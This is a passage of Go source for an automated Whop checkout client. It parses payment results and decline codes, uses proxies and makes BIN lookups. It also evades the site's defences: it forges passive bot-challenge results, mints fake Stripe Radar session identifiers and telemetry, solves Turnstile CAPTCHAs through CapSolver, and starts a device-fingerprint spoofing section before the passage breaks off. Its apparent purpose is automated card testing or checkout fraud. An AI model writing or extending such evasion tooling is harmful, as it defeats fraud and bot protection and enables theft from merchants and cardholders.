			return p[1]
		}
	}
	return "payment_failed"
}

// whopMessages pulls every human-readable message whop embeds in a checkout
// response: task failures/results, the errors map, error fields, requirements
// and any action-required prompt.
func whopMessages(data map[string]any) []string {
	out := []string{}
	seen := map[string]bool{}
	add := func(text, tag string) {
		if text == "" || seen[text] {
			return
		}
		seen[text] = true
		if tag != "" {
			out = append(out, text+" ["+tag+"]")
		} else {
			out = append(out, text)
		}
	}
	for _, tv := range asSlice(data["tasks"]) {
		t := asMap(tv)
		tag := strField(t, "status")
		if tag == "" {
			tag = strField(t, "stage")
		}
		if m, ok := t["message"]; ok && m != nil {
			add(fmt.Sprint(m), tag)
		}
	}
	for _, fv := range asMap(data["errors"]) {
		fm, ok := fv.(map[string]any)
		if !ok {
			continue
		}
		for _, msgs := range fm {
			if list, ok := msgs.([]any); ok {
				for _, m := range list {
					add(pyStr(m), "")
				}
			} else {
				add(pyStr(msgs), "")
			}
		}
	}
	// 2026-11 REST API shapes: errors are flat objects, not the old task list.
	for _, key := range []string{"last_confirm_error", "blocking_error", "last_payment_error"} {
		switch err := data[key].(type) {
		case map[string]any:
			msg := strField(err, "message")
			if msg == "" {
				msg = strField(err, "decline_code")
			}
			if msg == "" {
				msg = strField(err, "code")
			}
			tag := ""
			if c := strField(err, "code"); c != "" {
				tag = key
			}
			add(msg, tag)
		case string:
			add(err, "")
		}
	}
	for _, rv := range asSlice(data["requirements"]) {
		rm, ok := rv.(map[string]any)
		if !ok {
			continue
		}
		add(strField(rm, "message"), strField(rm, "code"))
	}
	naType := strField(asMap(data["next_action"]), "type")
	if naType != "" && naType != "wait_for_payment" && naType != "complete" {
		add("Action required: "+naType, "")
	}
	return out
}

// describeSession renders the raw server state of a checkout session response.
func describeSession(resp *httpResp) map[string]any {
	data, ok := resp.jsonMap()
	if !ok {
		raw := strings.TrimSpace(resp.text)
		if len(raw) > 400 {
			raw = raw[:400]
		}
		return map[string]any{"raw": raw}
	}
	pay := asMap(data["payment"])
	na := asMap(data["next_action"])
	errs := map[string]any{}
	for _, key := range []string{"last_confirm_error", "blocking_error", "last_payment_error"} {
		switch val := data[key].(type) {
		case map[string]any:
			s := strField(val, "code")
			if s == "" {
				s = strField(val, "decline_code")
			}
			if s == "" {
				s = strField(val, "message")
			}
			if s == "" {
				errs[key] = val
			} else {
				errs[key] = s
			}
		case string:
			if val != "" {
				errs[key] = val
			}
		}
	}
	quote := asMap(asMap(asMap(data["quote"])["breakdown"])["total"])
	out := map[string]any{
		"status":      data["status"],
		"payment":     pay["status"],
		"payment_id":  pay["id"],
		"settling":    truthy(pay["settling"]),
		"next_action": na["type"],
		"poll_after":  na["poll_after_seconds"],
		"errors":      errs,
		"amount":      quote["amount"],
		"currency":    quote["currency"],
	}
	skip := map[string]bool{
		"status": true, "payment": true, "next_action": true, "quote": true,
		"last_confirm_error": true, "blocking_error": true, "last_payment_error": true,
		"requirements": true, "items": true, "seller": true, "branding": true,
		"payment_method_configuration": true, "payment_method_options": true,
		"checkout_configuration": true, "available_currencies": true, "entry": true,
		"metadata": true,
	}
	extra := map[string]any{}
	for k, v := range data {
		if !skip[k] {
			extra[k] = v
		}
	}
	raw := jcompact(extra)
	if len(raw) > 400 {
		raw = raw[:400]
	}
	out["raw"] = raw
	return out
}

func formatSession(snap map[string]any) string {
	if len(snap) == 1 {
		if raw, ok := snap["raw"].(string); ok {
			if len(raw) > 300 {
				raw = raw[:300]
			}
			return "raw → " + raw
		}
	}
	var bits []string
	if truthy(snap["status"]) {
		bits = append(bits, "status="+pyStr(snap["status"]))
	}
	if truthy(snap["payment"]) {
		b := "payment=" + pyStr(snap["payment"])
		if truthy(snap["settling"]) {
			b += " (settling)"
		}
		if truthy(snap["payment_id"]) {
			b += " " + pyStr(snap["payment_id"])
		}
		bits = append(bits, b)
	} else if truthy(snap["payment_id"]) {
		bits = append(bits, "payment_id="+pyStr(snap["payment_id"]))
	}
	if truthy(snap["next_action"]) {
		bits = append(bits, "next_action="+pyStr(snap["next_action"]))
		if truthy(snap["poll_after"]) {
			bits = append(bits, "poll_after="+pyStr(snap["poll_after"]))
		}
	}
	if em, ok := snap["errors"].(map[string]any); ok && len(em) > 0 {
		keys := make([]string, 0, len(em))
		for k := range em {
			keys = append(keys, k)
		}
		sort.Strings(keys)
		parts := make([]string, 0, len(keys))
		for _, k := range keys {
			parts = append(parts, k+":"+pyStr(em[k]))
		}
		bits = append(bits, "errors="+strings.Join(parts, "; "))
	} else {
		bits = append(bits, "errors=none")
	}
	if snap["amount"] != nil {
		amt := fmt.Sprintf("amount=%v", snap["amount"])
		if truthy(snap["currency"]) {
			amt += " " + pyStr(snap["currency"])
		}
		bits = append(bits, strings.TrimRight(amt, " "))
	}
	return strings.Join(bits, " · ")
}

// responseBrief gives a short human-readable outcome from a whop checkout API
// response (valid JSON map).
func responseBrief(data map[string]any) string {
	msgs := whopMessages(data)
	if len(msgs) > 0 {
		return strings.Join(msgs, " · ")
	}
	var bits []string
	if data["status"] != nil {
		bits = append(bits, "status="+pyStr(data["status"]))
	}
	pay := asMap(data["payment"])
	if truthy(pay["status"]) {
		bits = append(bits, "payment="+pyStr(pay["status"]))
		if truthy(pay["settling"]) {
			bits = append(bits, "settling")
		}
	}
	if data["completed"] != nil {
		bits = append(bits, "completed="+pyStr(data["completed"]))
	}
	if tasks := asSlice(data["tasks"]); len(tasks) > 0 {
		bits = append(bits, fmt.Sprintf("tasks=%d", len(tasks)))
	}
	if len(bits) == 0 {
		// Bare error payloads (e.g. 422 {"email": "..."}) carry their message
		// as a plain string value — surface it instead of a useless "ok".
		keys := make([]string, 0, len(data))
		for k := range data {
			keys = append(keys, k)
		}
		sort.Strings(keys) // NOTE: Python dict order; sorted for determinism.
		for i, k := range keys {
			if i >= 8 {
				break
			}
			v := data[k]
			if s, ok := v.(string); ok && s != "" {
				bits = append(bits, k+": "+s)
			} else if l, ok := v.([]any); ok && len(l) > 0 {
				allStr := true
				ss := make([]string, 0, len(l))
				for _, x := range l {
					if xs, ok := x.(string); ok {
						ss = append(ss, xs)
					} else {
						allStr = false
						break
					}
				}
				if allStr {
					bits = append(bits, k+": "+strings.Join(ss, ", "))
				}
			}
		}
	}
	if len(bits) == 0 {
		return "ok"
	}
	return strings.Join(bits, " · ")
}

// checkoutOutcome classifies the real result of a checkout session call.
// Returns (kind, detail); kind ∈ ok|action|failed|pending|unknown.
func checkoutOutcome(resp *httpResp) (string, string) {
	if resp == nil {
		return "failed", "no response"
	}
	if resp.status < 200 || resp.status >= 300 {
		return "failed", resp.brief()
	}
	data, ok := resp.jsonMap()
	if !ok {
		t := strings.TrimSpace(resp.text)
		if len(t) > 200 {
			t = t[:200]
		}
		return "unknown", t
	}
	detail := strings.Join(whopMessages(data), " · ")
	if detail == "" {
		detail = resp.brief()
	}
	status := lower(data["status"])
	pay := asMap(data["payment"])
	payStatus := lower(pay["status"])
	naType := lower(asMap(data["next_action"])["type"])

	// A hard block or a rejected confirm is terminal regardless of status.
	if truthy(data["blocking_error"]) || truthy(data["last_confirm_error"]) {
		errV := data["last_confirm_error"]
		if !truthy(errV) {
			errV = data["blocking_error"]
		}
		msg := ""
		if em, ok := errV.(map[string]any); ok {
			msg = strField(em, "message")
		} else if errV != nil {
			msg = pyStr(errV)
		}
		code := classifyPaymentFailure(msg)
		if detail != code {
			return "failed", code + " · " + detail
		}
		return "failed", code
	}
	lastPayErr, lastPayIsMap := data["last_payment_error"].(map[string]any)
	// The payment is the money: it outranks every session-level status.
	if chargedStatuses[payStatus] {
		return "ok", detail
	}
	if deadStatuses[payStatus] {
		return "failed", detail
	}
	if payActions[payStatus] {
		// Needs a challenge step. Only `last_payment_error` makes it a decline.
		if lastPayIsMap && (truthy(lastPayErr["code"]) || truthy(lastPayErr["decline_code"]) || truthy(lastPayErr["message"])) {
			return "failed", detail
		}
		if isActionType(naType) || payStatus == "requires_action" {
			return "action", detail
		}
		return "pending", detail
	}
	if payStatus == "processing" {
		settle := ""
		if truthy(pay["settling"]) {
			settle = " · settling"
		}
		return "pending", "payment=processing" + settle
	}
	if isActionType(naType) {
		return "action", detail
	}
	// A completed session with no payment object at all (waitlist / free claim).
	if status == "completed" && payStatus == "" {
		return "ok", detail
	}
	if deadStatuses[status] {
		return "failed", detail
	}
	return "pending", detail
}

// pollDelay is the client-side cadence from next_action.poll_after_seconds,
// clamped to 1-60s, default 3s.
func pollDelay(data map[string]any, fallback float64) float64 {
	if data == nil {
		return fallback
	}
	na, ok := data["next_action"].(map[string]any)
	if !ok || na == nil {
		return fallback
	}
	val, ok := na["poll_after_seconds"]
	if !ok {
		return fallback
	}
	f, ok := asNumber(val)
	if !ok {
		return fallback
	}
	if _, isBool := val.(bool); isBool {
		return fallback
	}
	return math.Min(60.0, math.Max(1.0, f))
}

// ── HTTP response wrapper ───────────────────────────────────────────────────

type httpResp struct {
	status int
	text   string
	header http.Header
}

func (r *httpResp) ok2xx() bool { return r != nil && r.status >= 200 && r.status < 300 }

func (r *httpResp) jsonAny() (any, bool) {
	var v any
	if err := json.Unmarshal([]byte(r.text), &v); err != nil {
		return nil, false
	}
	return v, true
}

func (r *httpResp) jsonMap() (map[string]any, bool) {
	v, ok := r.jsonAny()
	if !ok {
		return nil, false
	}
	m, ok := v.(map[string]any)
	return m, ok && m != nil
}

// respBrief mirrors response_brief(resp): non-2xx bodies are plain text/brief.
func (r *httpResp) brief() string {
	if r == nil {
		return ""
	}
	if data, ok := r.jsonMap(); ok {
		return responseBrief(data)
	}
	if v, ok := r.jsonAny(); ok && v != nil {
		s := pyStr(v)
		if len(s) > 200 {
			s = s[:200]
		}
		return s
	}
	t := strings.TrimSpace(r.text)
	if len(t) > 200 {
		t = t[:200]
	}
	return t
}

func trunc(s string, n int) string {
	if len(s) > n {
		return s[:n]
	}
	return s
}

// ── HTTP client wrapper ─────────────────────────────────────────────────────
//
// One whopClient represents the curl_cffi Session: a shared cookie jar, a proxy
// and the default browser headers. Every request goes through do().

type whopClient struct {
	hc        *http.Client
	jar       *cookieJar
	proxyURL  *url.URL
	headers   map[string]string
	transport *http.Transport
	log       func(string)
	debugf    func(string, ...any)
}

// redactURL removes secret query values from a URL for debug output. It is the
// single gate for whopClient's HTTP debug lines, so it also redacts nested
// redirect-url/return wrappers (e.g. JWT tokens on Yuno/Whop return hops).
func redactURL(raw string) string {
	return redactYunoTokenURL(raw)
}

const redactedPlaceholder = "redacted"

// redactURLExcept redacts every query value except keep (for navigating
// links whose user-facing target should stay readable).
func redactURLExcept(raw, keep string) string {
	raw = strings.TrimSpace(raw)
	u, err := url.Parse(raw)
	if err != nil || !u.IsAbs() || u.RawQuery == "" {
		return scrubCreds(truncRunes(raw, 1000))
	}
	q := u.Query()
	if len(q) == 0 {
		return scrubCreds(truncRunes(raw, 1000))
	}
	redacted := false
	for k := range q {
		if k == keep {
			continue
		}
		q.Set(k, redactedPlaceholder)
		redacted = true
	}
	out := *u
	u.User = nil
	if redacted {
		out.RawQuery = q.Encode()
	}
	return scrubCreds(out.String())
}

// cookieEntry is a stored cookie. Domain without a leading dot is a host-only
// cookie; with a leading dot it applies to that domain and its subdomains.
type cookieEntry struct {
	Name     string
	Value    string
	Domain   string
	Path     string
	HostOnly bool
	Expires  time.Time // zero = session cookie
}

type cookieJar struct {
	mu      sync.Mutex
	cookies []*cookieEntry
}

func newCookieJar() *cookieJar { return &cookieJar{} }

// names returns the sorted cookie names in the jar (debug).
func (j *cookieJar) names() string {
	j.mu.Lock()
	defer j.mu.Unlock()
	names := make([]string, 0, len(j.cookies))
	for _, c := range j.cookies {
		names = append(names, c.Name)
	}
	sort.Strings(names)
	return strings.Join(names, ", ")
}

// describe returns "name=value" pairs with values masked (debug).
func (j *cookieJar) describe() string {
	j.mu.Lock()
	defer j.mu.Unlock()
	names := make([]string, 0, len(j.cookies))
	byName := map[string]string{}
	for _, c := range j.cookies {
		names = append(names, c.Name)
		byName[c.Name] = maskSecret(c.Value)
	}
	sort.Strings(names)
	parts := make([]string, 0, len(names))
	for _, n := range names {
		parts = append(parts, n+"="+byName[n])
	}
	return strings.Join(parts, "; ")
}

// maskSecret shows only a short prefix of a secret value.
func maskSecret(v string) string {
	if v == "" {
		return ""
	}
	if len(v) <= 8 {
		return "****"
	}
	return v[:6] + "…(" + strconv.Itoa(len(v)) + ")"
}

func domainMatch(host, cookieDomain string, hostOnly bool) bool {
	host = strings.ToLower(host)
	cd := strings.ToLower(cookieDomain)
	if hostOnly {
		return host == cd
	}
	cd = strings.TrimPrefix(cd, ".")
	return host == cd || strings.HasSuffix(host, "."+cd)
}

func pathMatch(reqPath, cookiePath string) bool {
	if cookiePath == "" {
		cookiePath = "/"
	}
	if reqPath == cookiePath {
		return true
	}
	if strings.HasPrefix(reqPath, cookiePath) {
		if strings.HasSuffix(cookiePath, "/") {
			return true
		}
		if len(reqPath) > len(cookiePath) && reqPath[len(cookiePath)] == '/' {
			return true
		}
	}
	return false
}

// get returns the value for name that would be sent to host (or the first
// match for name if host is empty), mirroring requests' session.cookies.get.
func (j *cookieJar) get(host, name string) string {
	j.mu.Lock()
	defer j.mu.Unlock()
	now := time.Now()
	for i := len(j.cookies) - 1; i >= 0; i-- {
		c := j.cookies[i]
		if c.Name != name {
			continue
		}
		if !c.Expires.IsZero() && now.After(c.Expires) {
			continue
		}
		if host != "" && !domainMatch(host, c.Domain, c.HostOnly) {
			continue
		}
		return c.Value
	}
	return ""
}

// set stores a cookie; domain with a leading dot is a domain cookie (as
// requests' cookies.set(name, value, domain='.whop.com')), otherwise host-only.
func (j *cookieJar) set(name, value, domain, path string) {
	if path == "" {
		path = "/"
	}
	hostOnly := !strings.HasPrefix(domain, ".")
	dom := strings.TrimPrefix(strings.ToLower(domain), ".")
	j.mu.Lock()
	defer j.mu.Unlock()
	for _, c := range j.cookies {
		if c.Name == name && c.Domain == dom && c.Path == path && c.HostOnly == hostOnly {
			c.Value = value
			return
		}
	}
	j.cookies = append(j.cookies, &cookieEntry{Name: name, Value: value, Domain: dom, Path: path, HostOnly: hostOnly})
}

// storeFromResponse applies Set-Cookie headers from resp for reqURL.
func (j *cookieJar) storeFromResponse(reqURL *url.URL, resp *http.Response) {
	host := strings.ToLower(reqURL.Hostname())
	now := time.Now()
	for _, c := range resp.Cookies() {
		if c.Name == "" {
			continue
		}
		ce := &cookieEntry{Name: c.Name, Value: c.Value, Path: c.Path, Expires: c.Expires, HostOnly: true}
		if ce.Path == "" {
			ce.Path = "/"
		}
		if c.Domain != "" {
			cd := strings.ToLower(strings.TrimPrefix(c.Domain, "."))
			// A Domain attribute is only honoured when it domain-matches the
			// request host (RFC 6265); otherwise treat as host-only.
			if strings.HasPrefix(c.Domain, ".") || cd == host || strings.HasSuffix(host, "."+cd) {
				ce.Domain = cd
				ce.HostOnly = false
			} else {
				ce.Domain = host
			}
		} else {
			ce.Domain = host
		}
		if !c.Expires.IsZero() && c.Expires.Before(now) {
			// Deletion cookie: drop any existing entry.
			j.mu.Lock()
			out := j.cookies[:0]
			for _, old := range j.cookies {
				if old.Name == ce.Name && old.Domain == ce.Domain && old.Path == ce.Path {
					continue
				}
				out = append(out, old)
			}
			j.cookies = out
			j.mu.Unlock()
			continue
		}
		j.mu.Lock()
		replaced := false
		for _, old := range j.cookies {
			if old.Name == ce.Name && old.Domain == ce.Domain && old.Path == ce.Path {
				old.Value = ce.Value
				old.Expires = ce.Expires
				old.HostOnly = ce.HostOnly
				replaced = true
				break
			}
		}
		if !replaced {
			j.cookies = append(j.cookies, ce)
		}
		j.mu.Unlock()
	}
}

func (j *cookieJar) headerFor(u *url.URL) string {
	host := strings.ToLower(u.Hostname())
	reqPath := u.EscapedPath()
	if reqPath == "" {
		reqPath = "/"
	}
	j.mu.Lock()
	defer j.mu.Unlock()
	now := time.Now()
	var parts []string
	for _, c := range j.cookies {
		if !c.Expires.IsZero() && now.After(c.Expires) {
			continue
		}
		if !domainMatch(host, c.Domain, c.HostOnly) || !pathMatch(reqPath, c.Path) {
			continue
		}
		v := c.Value
		if strings.ContainsAny(v, " ;,\"\\") {
			v = `"` + strings.NewReplacer(`\`, `\\`, `"`, `\"`).Replace(v) + `"`
		}
		parts = append(parts, c.Name+"="+v)
	}
	return strings.Join(parts, "; ")
}

// newWhopClient builds the session client. proxy *url.URL may be nil.
func newWhopClient(proxy *url.URL, headers map[string]string, logf func(string)) *whopClient {
	tr := newHardenedTransport(proxy)
	return &whopClient{
		hc:        &http.Client{Transport: tr, Jar: nil, Timeout: 0},
		jar:       newCookieJar(),
		proxyURL:  proxy,
		headers:   headers,
		transport: tr,
		log:       logf,
	}
}

// plainClient returns a hardened stdlib client (optional proxy) for BIN /
// ipinfo / Nominatim / CapSolver / Stripe PI calls (requests.get in the
// reference).
func plainClient(proxy *url.URL) *http.Client {
	return &http.Client{Transport: newHardenedTransport(proxy)}
}

type reqOpts struct {
	method      string
	url         string
	headers     map[string]string
	body        []byte
	contentType string
	timeout     time.Duration
	// rawBody sends body untouched (binary); otherwise body is sent as-is too
	// (all callers pre-encode JSON), so this flag is informational only.
	noDefaultHeaders bool
	// noRedirect returns the first 3xx response instead of following it
	// (used by the 3DS return-chain walker).
	noRedirect bool
}

func (c *whopClient) do(ctx context.Context, o reqOpts) (*httpResp, error) {
	if o.method == "" {
		o.method = http.MethodGet
	}
	if o.timeout <= 0 {
		o.timeout = httpTimeoutDefault
	}
	cctx, cancel := context.WithTimeout(ctx, o.timeout)
	defer cancel()
	var rdr io.Reader
	if o.body != nil {
		rdr = bytes.NewReader(o.body)
	}
	req, err := http.NewRequestWithContext(cctx, o.method, o.url, rdr)
	if err != nil {
		return nil, err
	}
	// Default headers first, then per-request headers override. An explicit
	// empty value in the per-request headers is sent as empty (matches
	// curl_cffi/requests semantics for referer='').
	if !o.noDefaultHeaders {
		for k, v := range c.headers {
			req.Header.Set(k, v)
		}
	}
	for k, v := range o.headers {
		if strings.EqualFold(k, "content-type") && v == "" {
			req.Header.Del("Content-Type")
			continue
		}
		if strings.EqualFold(k, "content-type") {
			req.Header.Set("Content-Type", v)
			continue
		}
		req.Header.Set(k, v)
	}
	if o.contentType != "" {
		req.Header.Set("Content-Type", o.contentType)
	}
	if o.body != nil && req.Header.Get("Content-Type") == "" && o.contentType == "" {
		// XHR.send(Uint8Array) sends no Content-Type; leave it unset.
	}
	if ck := c.jar.headerFor(req.URL); ck != "" {
		req.Header.Set("Cookie", ck)
	}
	reqStart := time.Now()
	hc := c.hc
	if o.noRedirect {
		cp := *c.hc
		cp.CheckRedirect = func(req *http.Request, via []*http.Request) error {
			return http.ErrUseLastResponse
		}
		hc = &cp
	}
	resp, err := hc.Do(req)
	elapsed := time.Since(reqStart)
	if err != nil {
		if c.debugf != nil {
			c.debugf("HTTP %s %s → error after %s: %s", o.method, redactURL(o.url), elapsed.Round(time.Millisecond), truncRunes(scrubCreds(err.Error()), 160))
		}
		return nil, fmt.Errorf("%s", scrubCreds(err.Error()))
	}
	defer resp.Body.Close()
	c.jar.storeFromResponse(req.URL, resp)
	data, rerr := io.ReadAll(io.LimitReader(resp.Body, 32<<20))
	if rerr != nil {
		return nil, rerr
	}
	if c.debugf != nil {
		c.debugf("HTTP %s %s → %d in %s (%d bytes)", o.method, redactURL(o.url), resp.StatusCode, elapsed.Round(time.Millisecond), len(data))
	}
	return &httpResp{status: resp.StatusCode, text: string(data), header: resp.Header}, nil
}

func (c *whopClient) get(ctx context.Context, rawURL string, headers map[string]string, timeout time.Duration) (*httpResp, error) {
	return c.do(ctx, reqOpts{method: http.MethodGet, url: rawURL, headers: headers, timeout: timeout})
}

func (c *whopClient) postRaw(ctx context.Context, rawURL string, headers map[string]string, body []byte, timeout time.Duration) (*httpResp, error) {
	return c.do(ctx, reqOpts{method: http.MethodPost, url: rawURL, headers: headers, body: body, timeout: timeout})
}

func (c *whopClient) patchRaw(ctx context.Context, rawURL string, headers map[string]string, body []byte, timeout time.Duration) (*httpResp, error) {
	return c.do(ctx, reqOpts{method: http.MethodPatch, url: rawURL, headers: headers, body: body, timeout: timeout})
}

// plainGetJSON performs a simple GET via a fresh plain client and decodes the
// body as JSON (for BIN providers / ipinfo / Nominatim).
func plainDo(ctx context.Context, proxy *url.URL, method, rawURL string, headers map[string]string, body []byte, timeout time.Duration) (*httpResp, error) {
	cli := &http.Client{Transport: newHardenedTransport(proxy), Timeout: timeout}
	cctx, cancel := context.WithTimeout(ctx, timeout)
	defer cancel()
	var rdr io.Reader
	if body != nil {
		rdr = bytes.NewReader(body)
	}
	req, err := http.NewRequestWithContext(cctx, method, rawURL, rdr)
	if err != nil {
		return nil, err
	}
	for k, v := range headers {
		req.Header.Set(k, v)
	}
	resp, err := cli.Do(req)
	if err != nil {
		return nil, fmt.Errorf("%s", scrubCreds(err.Error()))
	}
	defer resp.Body.Close()
	data, err := io.ReadAll(io.LimitReader(resp.Body, 8<<20))
	if err != nil {
		return nil, err
	}
	return &httpResp{status: resp.StatusCode, text: string(data), header: resp.Header}, nil
}

func withQuery(rawURL string, params map[string]string) string {
	u, err := url.Parse(rawURL)
	if err != nil {
		return rawURL
	}
	q := u.Query()
	// Deterministic order: encoded manually by callers where param order matters,
	// but servers do not care; sort for reproducible logs.
	keys := make([]string, 0, len(params))
	for k := range params {
		keys = append(keys, k)
	}
	sort.Strings(keys)
	for _, k := range keys {
		q.Set(k, params[k])
	}
	u.RawQuery = q.Encode()
	return u.String()
}

// orderedQuery builds rawURL?k=v&... preserving the given order.
func orderedQuery(rawURL string, kv ...string) string {
	var sb strings.Builder
	sb.WriteString(rawURL)
	for i := 0; i+1 < len(kv); i += 2 {
		if i == 0 {
			sb.WriteByte('?')
		} else {
			sb.WriteByte('&')
		}
		sb.WriteString(url.QueryEscape(kv[i]))
		sb.WriteByte('=')
		sb.WriteString(url.QueryEscape(kv[i+1]))
	}
	return sb.String()
}

// ── Bot challenge handling (reference L480-695) ─────────────────────────────
//
// Python keeps the challenge state in a module global; here it is per run
// (passive = status string for Whop-Challenge-Passive, active = Whop-Challenge).

type challengeState struct {
	passive  string
	active   string
	capKey   string // CapSolver key (optional; empty = no solver)
	emit     func(string)
	passiveB [2]float64
	budget   time.Duration
}

func newChallengeState(capKey string, emit func(string)) *challengeState {
	return &challengeState{
		capKey:   strings.TrimSpace(capKey),
		emit:     emit,
		passiveB: [2]float64{7.0, 10.0},
		budget:   45 * time.Second,
	}
}

func (ch *challengeState) passiveHeaders() map[string]string {
	h := map[string]string{}
	if ch.passive != "" {
		h["Whop-Challenge-Passive"] = ch.passive
	}
	if ch.active != "" {
		h["Whop-Challenge"] = ch.active
	}
	return h
}

func mergeHeaders(ms ...map[string]string) map[string]string {
	out := map[string]string{}
	for _, m := range ms {
		for k, v := range m {
			out[k] = v
		}
	}
	return out
}

// primeChallenge requests a passive challenge before the confirmation token.
// Best-effort: any failure leaves the previous value in place.
func (ch *challengeState) primeChallenge(ctx context.Context, c *whopClient, accountID string) {
	resp, err := c.postRaw(ctx, apiConfirmationTokens+"/challenge",
		mergeHeaders(map[string]string{
			"accept":       "application/json",
			"content-type": "application/json",
			"origin":       "https://whop.com",
			"referer":      "https://whop.com/",
		}, ch.passiveHeaders()),
		[]byte(jcompact(map[string]any{"account_id": accountID})), httpTimeoutDefault)
	if err != nil || resp.status >= 300 {
		return
	}
	data, ok := resp.jsonMap()
	if !ok {
		return
	}
	token := strField(data, "challenge_token")
	if token == "" {
		return
	}
	budget := randFloat(ch.passiveB[0], ch.passiveB[1])
	ch.emit(fmt.Sprintf("Passive challenge mounted (budget %.1fs, no JS solver)", budget))
	sleepSec(budget)
	ch.passive = "unsolved " + token + " failed budget-600010"
	ch.emit("Passive challenge → budget failure reported")
}

// createRadarSession opens a Stripe Radar session and returns the headers the
// confirmation-token call carries. Best-effort: {} on failure.
func (r *whopRun) createRadarSession(ctx context.Context, c *whopClient) map[string]string {
	muid := c.jar.get("whop.com", "__stripe_mid")
	if muid == "" {
		muid = tokenHex(21)
	}
	sid := c.jar.get("whop.com", "__stripe_sid")
	if sid == "" {
		sid = tokenHex(21)
	}
	// Keep the jar consistent with whatever we minted.
	if c.jar.get("whop.com", "__stripe_mid") == "" {
		c.jar.set("__stripe_mid", muid, ".whop.com", "/")
	}
	if c.jar.get("whop.com", "__stripe_sid") == "" {
		c.jar.set("__stripe_sid", sid, ".whop.com", "/")
	}
	form := url.Values{}
	form.Set("guid", tokenHex(21))
	form.Set("muid", muid)
	form.Set("sid", sid)
	form.Set("referrer", "https://whop.com")
	form.Set("payment_user_agent", stripeJSAgent)
	form.Set("key", r.cfg.StripePK)
	form.Set("_stripe_version", stripeAPIVersion)
	resp, err := c.postRaw(ctx, "https://api.stripe.com/v1/radar/session",
		map[string]string{
			"content-type": "application/x-www-form-urlencoded",
			"origin":       "https://js.stripe.com",
			"referer":      "https://js.stripe.com/",
		}, []byte(form.Encode()), httpTimeoutDefault)
	if err != nil || resp.status >= 300 {
		return map[string]string{}
	}
	data, ok := resp.jsonMap()
	if !ok {
		return map[string]string{}
	}
	rse := strField(data, "id")
	if rse == "" {
		return map[string]string{}
	}
	r.lineInfo("Stripe Radar session linked")
	return map[string]string{
		"x-stripe-radar-session": rse,
		"x-stripe-radar-collection": jcompact(map[string]any{
			"version": 1, "status": "ready", "elapsed_ms": randInt(8000, 13000),
		}),
	}
}

func decodeJWTPayload(token string) map[string]any {
	parts := strings.Split(token, ".")
	if len(parts) < 2 {
		return map[string]any{}
	}
	part := parts[1]
	if m := len(part) % 4; m != 0 {
		part += strings.Repeat("=", 4-m)
	}
	raw, err := base64.URLEncoding.DecodeString(part)
	if err != nil {
		raw, err = base64.RawURLEncoding.DecodeString(parts[1])
		if err != nil {
			return map[string]any{}
		}
	}
	var v any
	if err := json.Unmarshal(raw, &v); err != nil {
		return map[string]any{}
	}
	m, _ := v.(map[string]any)
	if m == nil {
		return map[string]any{}
	}
	return m
}

// challengeRequiredResp parses a `challenge_required` error body, or nil.
func challengeRequiredResp(resp *httpResp) map[string]any {
	if resp == nil {
		return nil
	}
	data, ok := resp.jsonMap()
	if !ok {
		return nil
	}
	errMap, ok := data["error"].(map[string]any)
	if !ok || strField(errMap, "type") != "challenge_required" {
		return nil
	}
	return errMap
}

func (ch *challengeState) capsolverTurnstile(ctx context.Context, siteKey, pageURL, action, cdata string) string {
	if ch.capKey == "" {
		return ""
	}
	meta := map[string]any{}
	if action != "" {
		meta["action"] = action
	}
	if cdata != "" {
		meta["cdata"] = cdata
	}
	task := map[string]any{
		"type":       "AntiTurnstileTaskProxyLess",
		"websiteURL": pageURL,
		"websiteKey": siteKey,
		"metadata":   meta,
	}
	r, err := plainDo(ctx, nil, http.MethodPost, "https://api.capsolver.com/createTask",
		map[string]string{"content-type": "application/json"},
		[]byte(jcompact(map[string]any{"clientKey": ch.capKey, "task": task})), httpTimeoutDefault)
	if err != nil {
		return ""
	}
	body, _ := r.jsonMap()
	taskID := strField(body, "taskId")
	if taskID == "" {
		return ""
	}
	deadline := time.Now().Add(ch.budget)
	for time.Now().Before(deadline) {
		time.Sleep(2 * time.Second)
		rr, err := plainDo(ctx, nil, http.MethodPost, "https://api.capsolver.com/getTaskResult",
			map[string]string{"content-type": "application/json"},
			[]byte(jcompact(map[string]any{"clientKey": ch.capKey, "taskId": taskID})), httpTimeoutDefault)
		if err != nil {
			continue
		}
		rb, _ := rr.jsonMap()
		switch strField(rb, "status") {
		case "ready":
			sol := asMap(rb["solution"])
			if t := strField(sol, "token"); t != "" {
				return t
			}
			return strField(sol, "gRecaptchaResponse")
		case "failed":
			return ""
		}
		if truthy(rb["errorId"]) {
			return ""
		}
	}
	return ""
}

// solveChallenge answers an active bot challenge and pins the proof header.
func (ch *challengeState) solveChallenge(ctx context.Context, errMap map[string]any) bool {
	token := strField(errMap, "challenge_token")
	if token == "" {
		token = strField(errMap, "token")
	}
	if token == "" {
		return false
	}
	payload := decodeJWTPayload(token)
	pageURL := strField(payload, "page")
	provider := ""
	for _, cv := range asSlice(payload["challenges"]) {
		chal, ok := cv.(map[string]any)
		if !ok {
			continue
		}
		provider = strField(chal, "provider")
		if strings.ToLower(strField(chal, "vendor")) != "turnstile" {
			continue
		}
		params := asMap(chal["params"])
		solved := ch.capsolverTurnstile(ctx, strField(chal, "site_key"), pageURL, strField(params, "action"), strField(params, "cdata"))
		if solved != "" {
			ch.active = provider + " " + token + " " + solved
			ch.passive = "unsolved " + token + " solved"
			ch.emit(fmt.Sprintf("Bot challenge solved (%s) — retrying", provider))
			return true
		}
	}
	ch.emit("Bot challenge required — no solver configured (challenge_required)")
	return false
}

// postWithChallenge POSTs once and transparently answers a `challenge_required`
// once (when a CapSolver proof can be minted).
func (r *whopRun) postWithChallenge(ctx context.Context, c *whopClient, rawURL string, headers map[string]string, body []byte, timeout time.Duration) (*httpResp, error) {
	resp, err := c.postRaw(ctx, rawURL, headers, body, timeout)
	if err != nil || !r.challengeEnabled {
		return resp, err
	}
	if ce := challengeRequiredResp(resp); ce != nil && r.ch.solveChallenge(ctx, ce) {
		headers = mergeHeaders(headers, r.ch.passiveHeaders())
		return c.postRaw(ctx, rawURL, headers, body, timeout)
	}
	return resp, nil
}

// ── Identity, device fingerprint and telemetry (reference L728-1366) ───────

const (
	fontProbe   = "Arial|Arial Black|Arial Narrow|Calibri|Cambria|Candara|Comic Sans MS|Consolas|Courier|Courier New|Georgia|Impact|Lucida Console|Microsoft Sans Serif|Palatino Linotype|Segoe UI|Tahoma|Times New Roman|Trebuchet MS|Verdana|Segoe UI Light|Segoe UI Semibold|Segoe UI Emoji|Lucida Sans Unicode|Franklin Gothic Medium|Garamond|Century Gothic|MS Gothic|MS PGothic|SimSun|Nimbus Mono PS|Ubuntu Mono|Cantarell|Noto Sans"
